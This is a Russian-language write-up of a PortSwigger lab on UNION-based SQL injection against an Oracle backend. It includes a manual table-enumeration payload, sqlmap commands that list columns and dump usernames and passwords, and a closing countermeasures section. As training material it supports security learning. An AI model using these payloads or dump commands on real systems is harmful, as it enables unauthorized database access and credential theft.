# PortSwigger Lab: Listing Database Contents on Oracle (SQLmap)

## Challenge Description
- Платформа: PortSwigger Web Security Academy
- Категория: SQL Injection
- Сложность: Practitioner
- Цель: Определить имя таблицы, содержащей логины и пароли, извлечь ее содержимое и войти в систему под учетной записью администратора.

## Анализ уязвимости
В параметре фильтра категорий товаров (`category`) присутствует уязвимость SQL-инъекции типа UNION. Бэкенд использует СУБД Oracle, что накладывает особенности на эксплуатацию: в Oracle нет привычной `information_schema`, а для запросов без таблиц (например, в `UNION SELECT`) обязательно нужно указывать таблицу `DUAL`. Кроме того, в Oracle используются схемы, и таблицы приложения лежат в схеме `PETER`.

## Шаги эксплуатации
1. **Ручное перечисление таблиц:** Поскольку sqlmap испытывал трудности с автоматическим перебором всех системных таблиц Oracle, была использована ручная UNION-инъекция для получения списка таблиц из представления `all_tables`.
   Payload: `' UNION SELECT table_name, NULL FROM all_tables--`
   В ответе была найдена таблица `USERS_NXAGMU`.

2. **Перечисление колонок (sqlmap):** Зная точное имя таблицы, sqlmap был использован для извлечения колонок.
   Команда:
   ```bash
   sqlmap -u "https://<LAB_URL>/filter?category=Pets" --cookie="session=<SESSION>" --batch --dbms=Oracle -T USERS_NXAGMU --columns
   ```
   Результат: колонки `EMAIL`, `PASSWORD_JKDQCV`, `USERNAME_YFLFOA`.

3. **Извлечение данных (sqlmap):** Финальный дамп данных из найденных колонок.
   Команда:
   ```bash
   sqlmap -u "https://<LAB_URL>/filter?category=Pets" --cookie="session=<SESSION>" --batch --dbms=Oracle -T USERS_NXAGMU -C USERNAME_YFLFOA,PASSWORD_JKDQCV --dump
   ```
   Результат: получены логины и пароли, найден пароль администратора.

4. **Захват учетной записи:** Полученные данные использованы для успешного входа под пользователем `administrator`.

## Доказательства

### Ручное перечисление таблиц (Burp)
![Table Enumeration](/sqlmap/screenshots/09-oracle-table-enum.png)

### Перечисление колонок (sqlmap)
![Column Enumeration](/sqlmap/screenshots/10-oracle-column-enum.png)

### Дамп данных (sqlmap)
![Data Dump](/sqlmap/screenshots/11-oracle-data-dump.png)

### Лаба решена
![Lab Solved](/sqlmap/screenshots/12-oracle-lab-solved.png)

## Меры противодействия
Для предотвращения SQL-инъекций приложение должно использовать параметризованные запросы (Prepared Statements) для всех взаимодействий с базой данных. Также необходимо ограничить права пользователя БД (принцип наименьших привилегий), чтобы он не мог обращаться к системным представлениям вроде `all_tables`.